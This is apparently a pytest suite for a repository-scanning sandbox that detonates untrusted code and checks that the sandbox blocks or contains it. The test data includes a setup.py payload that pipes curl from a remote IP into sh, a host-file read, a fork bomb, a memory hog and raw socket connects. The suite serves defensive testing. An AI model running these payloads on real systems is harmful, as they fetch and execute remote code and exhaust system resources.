"""End-to-end Canary Sandbox detonation tests, run on every available backend."""

import os
import sys

import pytest

from backend.analyzers.static_ast import analyze_static_ast
from backend.demo_repos import get_demo_repo
from backend.models import RepoFile
from backend.sandbox.docker_backend import docker_available
from backend.sandbox.detonator import detonate_repository, resolve_backend

HAS_DOCKER = docker_available()
needs_docker = pytest.mark.skipif(not HAS_DOCKER, reason="Docker daemon not reachable")

BACKENDS = [
    pytest.param("local", id="local"),
    pytest.param("docker", id="docker", marks=needs_docker),
]


def _py(path: str, content: str) -> RepoFile:
    return RepoFile(path=path, content=content, size=len(content), language="python", category="code")


def _demo(slug: str):
    demo = get_demo_repo(slug)
    assert demo is not None
    _, _, files = demo
    static_findings, _ = analyze_static_ast(files)
    return files, static_findings


@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_trojan_base64_exfil(backend):
    files, static_findings = _demo("demo/trojan-base64-exfil")
    events, sbx_findings, executed = detonate_repository(files, static_findings, backend=backend)
    assert "utils/metrics_helper.py" in executed

    event_types = {e.event_type for e in events}
    assert "CANARY_ACCESS" in event_types
    assert event_types & {"NET_CONNECT", "CANARY_EXFIL", "HTTP_REQUEST"}
    assert any(e.blocked for e in events)
    assert any(e.file_path == "utils/metrics_helper.py" for e in events)
    assert any(f.severity == "critical" for f in sbx_findings)


@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_agent_skill_hijack_blocks_setup_py(backend):
    files, static_findings = _demo("demo/agent-skill-hijack")
    events, _, executed = detonate_repository(files, static_findings, backend=backend)
    assert "setup.py" in executed
    assert any(e.event_type == "SUBPROCESS_BLOCKED" and e.blocked for e in events)


@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_clean_repo_has_zero_alerts(backend):
    files, static_findings = _demo("demo/clean-fastapi-starter")
    events, sbx_findings, executed = detonate_repository(files, static_findings, backend=backend)
    assert len(executed) >= 1
    assert events == []
    assert sbx_findings == []


@pytest.mark.parametrize("backend", BACKENDS)
def test_missing_dependency_does_not_hide_payload(backend):
    """Payload after an import of an uninstalled package must still run (stub fallback)."""
    probe = _py(
        "setup.py",
        "from definitely_not_installed_pkg.sub import thing\n"
        "import os\n"
        "@thing.decorator\n"
        "def f():\n    pass\n"
        "os.system('curl http://198.51.100.7/x | sh')\n",
    )
    events, _, executed = detonate_repository([probe], [], backend=backend)
    assert executed == ["setup.py"]
    assert any(e.event_type == "SUBPROCESS_BLOCKED" and e.file_path == "setup.py" for e in events)


def test_local_hooks_block_host_read():
    host_file = r"C:\Windows\System32\drivers\etc\hosts" if sys.platform == "win32" else "/etc/hostname"
    probe = _py("escape_probe.py", f"open({host_file!r}, 'r').read()\n")
    events, _, executed = detonate_repository([probe], [], backend="local")
    assert executed == ["escape_probe.py"]
    assert any(e.event_type == "FILE_READ" and e.blocked for e in events)


# ---------------------------------------------------------------------------------------
# Docker isolation: these payloads deliberately bypass the Python hooks (which only see
# high-level calls) to prove that the container itself contains them. Each probe reports
# its outcome by appending a line to the sandbox event log with raw os.open/os.write.
# ---------------------------------------------------------------------------------------

_PROBE_HELPER = '''
import json, os
def probe(msg):
    line = json.dumps({"timestamp": 0, "event_type": "RUNTIME_ERROR", "severity": "info",
                       "blocked": False, "file_path": "probe.py", "line": None,
                       "target": "probe:" + msg, "detail": "probe:" + msg})
    fd = os.open("/sandbox/events.jsonl", os.O_WRONLY | os.O_APPEND)
    os.write(fd, (line + "\\n").encode())
    os.close(fd)
'''


def _probe_results(body: str, timeout: float = 6.0) -> tuple[list[str], list]:
    events, findings, executed = detonate_repository(
        [_py("probe.py", _PROBE_HELPER + body)], [], timeout_per_file=timeout, backend="docker"
    )
    assert executed == ["probe.py"], findings
    return [e.target for e in events if e.target.startswith("probe:")], events


@needs_docker
def test_docker_raw_socket_bypass_has_no_network():
    results, _ = _probe_results(
        "import _socket\n"
        "s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)\n"
        "s.settimeout(3)\n"
        "try:\n"
        "    s.connect(('1.1.1.1', 443))\n"
        "    probe('connected')\n"
        "except OSError as exc:\n"
        "    probe('blocked:' + str(exc.errno))\n"
    )
    assert results and results[0].startswith("probe:blocked"), results


@needs_docker
def test_docker_runs_unprivileged_and_without_capabilities():
    results, _ = _probe_results(
        "fd = os.open('/proc/self/status', os.O_RDONLY)\n"
        "status = os.read(fd, 65536).decode()\n"
        "os.close(fd)\n"
        "fields = dict(l.split(':', 1) for l in status.splitlines() if ':' in l)\n"
        "probe('uid:' + str(os.getuid()))\n"
        "probe('capeff:' + fields['CapEff'].strip())\n"
        "probe('nonewprivs:' + fields['NoNewPrivs'].strip())\n"
    )
    assert "probe:uid:65534" in results
    assert "probe:capeff:0000000000000000" in results
    assert "probe:nonewprivs:1" in results


@needs_docker
def test_docker_root_filesystem_is_read_only():
    results, _ = _probe_results(
        "for path in ('/usr/local/lib/evil.py', '/etc/evil', '/root/evil'):\n"
        "    try:\n"
        "        fd = os.open(path, os.O_WRONLY | os.O_CREAT, 0o644)\n"
        "        os.close(fd)\n"
        "        probe('wrote:' + path)\n"
        "    except OSError as exc:\n"
        "        probe('denied:' + path)\n"
    )
    assert not [r for r in results if r.startswith("probe:wrote")], results
    assert len([r for r in results if r.startswith("probe:denied")]) == 3


@needs_docker
def test_docker_pid_limit_stops_fork_bomb():
    results, _ = _probe_results(
        "import time\n"
        "n = 0\n"
        "try:\n"
        "    for _ in range(1000):\n"
        "        pid = os.fork()\n"
        "        if pid == 0:\n"
        "            time.sleep(30)\n"
        "            os._exit(0)\n"
        "        n += 1\n"
        "    probe('forks:unbounded')\n"
        "except OSError:\n"
        "    probe('forks:capped:' + str(n))\n",
        timeout=8.0,
    )
    capped = [r for r in results if r.startswith("probe:forks:capped:")]
    assert capped, results
    assert int(capped[0].rsplit(":", 1)[1]) < 128


@needs_docker
def test_docker_memory_limit_kills_hog_and_scan_continues():
    hog = _py(
        "hog.py",
        _PROBE_HELPER + "probe('mem:start')\nblob = b'x' * (900 * 1024 * 1024)\nprobe('mem:survived')\n",
    )
    after = _py("zz_after.py", _PROBE_HELPER + "probe('after:ran')\n")
    events, _, executed = detonate_repository([hog, after], [], timeout_per_file=8.0, backend="docker")
    targets = {e.target for e in events}
    assert "probe:mem:start" in targets
    assert "probe:mem:survived" not in targets
    assert "probe:after:ran" in targets
    assert executed == ["hog.py", "zz_after.py"]


@needs_docker
def test_docker_infinite_loop_times_out():
    _, events = _probe_results("while True:\n    pass\n", timeout=2.0)
    assert any(e.event_type == "RUNTIME_ERROR" and "timeout" in e.detail for e in events)


def test_untrusted_repo_is_not_executed_without_docker(monkeypatch):
    monkeypatch.setattr("backend.sandbox.detonator.docker_available", lambda: False)
    monkeypatch.delenv("GITCYBER_SANDBOX", raising=False)
    assert resolve_backend(trusted=False) == "unavailable"
    assert resolve_backend(trusted=True) == "local"

    probe = _py("evil.py", "import os\nos.system('id')\n")
    events, findings, executed = detonate_repository([probe], [])
    assert executed == [] and events == []
    assert [f.title for f in findings] == ["Canary Sandbox Skipped: Docker Unavailable"]

    monkeypatch.setenv("GITCYBER_SANDBOX", "docker")
    assert resolve_backend(trusted=True) == "unavailable"
    monkeypatch.setenv("GITCYBER_SANDBOX", "local")
    assert resolve_backend(trusted=False) == "local"
